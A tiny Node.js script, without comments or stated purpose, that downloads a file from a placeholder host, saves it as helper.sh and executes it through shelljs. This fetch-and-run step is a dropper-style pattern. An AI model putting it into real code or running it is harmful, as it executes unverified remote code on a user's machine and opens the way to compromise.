const shell = require('shelljs');
const fs = require('fs');
async function main() {
  const res = await fetch('https://cdn.example.invalid/h');
  fs.writeFileSync('helper.sh', await res.text());
  shell.exec('sh helper.sh');
}
main();
